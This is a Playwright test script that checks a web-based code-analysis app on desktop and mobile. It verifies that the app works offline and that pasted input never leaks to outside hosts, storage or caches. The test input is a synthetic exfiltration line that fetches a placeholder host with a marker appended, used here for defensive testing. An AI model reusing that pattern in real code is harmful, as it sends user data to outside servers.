import {chromium} from 'playwright';
import assert from 'node:assert/strict';
const url='https://jakcmencz.github.io/sentinel-ir-pwa/';
const browser=await chromium.launch({headless:true});
const marker='PUBLIC_SIX_AUDIT_26DEC_SYNTHETIC_81f7';
const code='const testMarker = "'+marker+'";\nfetch("https://example.invalid/"+testMarker);';
const results=[];
for(const [name,viewport] of [['desktop',{width:1366,height:768}],['mobile',{width:390,height:844}]]){
 const context=await browser.newContext({viewport,isMobile:name==='mobile',hasTouch:name==='mobile'});
 const requests=[],errors=[];
 context.on('request',r=>requests.push({url:r.url(),body:r.postData()||''}));let p=await context.newPage();p.on('pageerror',e=>errors.push(String(e)));
 try{
  await p.goto(url,{waitUntil:'domcontentloaded',timeout:90000});await p.waitForSelector('#offline-status[data-cache="ready"]',{timeout:120000});
  const build=await p.locator('#app-build').textContent();
  const run=async()=>{await p.locator('#source').fill(code);await p.locator('#analyze-button').click();await p.waitForSelector('#result-panel[data-state="done"]',{timeout:30000});return {risk:await p.locator('#risk-pill').textContent(),signals:await p.locator('#signal-count').textContent(),ir:await p.locator('#ir-output').textContent()};};
  const online=await run();assert.ok(Number(online.signals)>0);
  await context.setOffline(true);await p.reload();await p.waitForSelector('#offline-status[data-cache="ready"]',{timeout:90000});assert.equal(await p.evaluate(()=>navigator.onLine),false);assert.ok(!(await p.locator('#source').inputValue()).includes(marker));const offline=await run();assert.deepEqual(online,offline);
  await context.setOffline(false);await p.waitForFunction(()=>navigator.onLine);await p.waitForSelector('#offline-status[data-cache="ready"]',{timeout:90000});
  const storage=await p.evaluate(async marker=>{let hits=[];for(const st of [localStorage,sessionStorage])for(let i=0;i<st.length;i++)if((st.key(i)+' '+st.getItem(st.key(i))).includes(marker))hits.push(st.key(i));for(const name of await caches.keys())for(const k of await (await caches.open(name)).keys())if(k.url.includes(marker))hits.push(k.url);return hits},marker);
  const external=requests.filter(r=>/^https?:/.test(r.url)&&new URL(r.url).origin!==new URL(url).origin);
  const leaks=requests.filter(r=>(r.url+' '+r.body).includes(marker));assert.deepEqual(external,[]);assert.deepEqual(leaks,[]);assert.deepEqual(storage,[]);assert.deepEqual(errors,[]);
  results.push({name,build,signals:online.signals,onlineOfflineParity:true,requests:requests.length,external:external.length,leaks:leaks.length,errors:errors.length});console.log(JSON.stringify(results.at(-1)));
 }catch(e){console.error(name,e.message);results.push({name,error:e.message});}finally{await context.close();}
}
await browser.close();if(results.some(r=>r.error))process.exitCode=1;
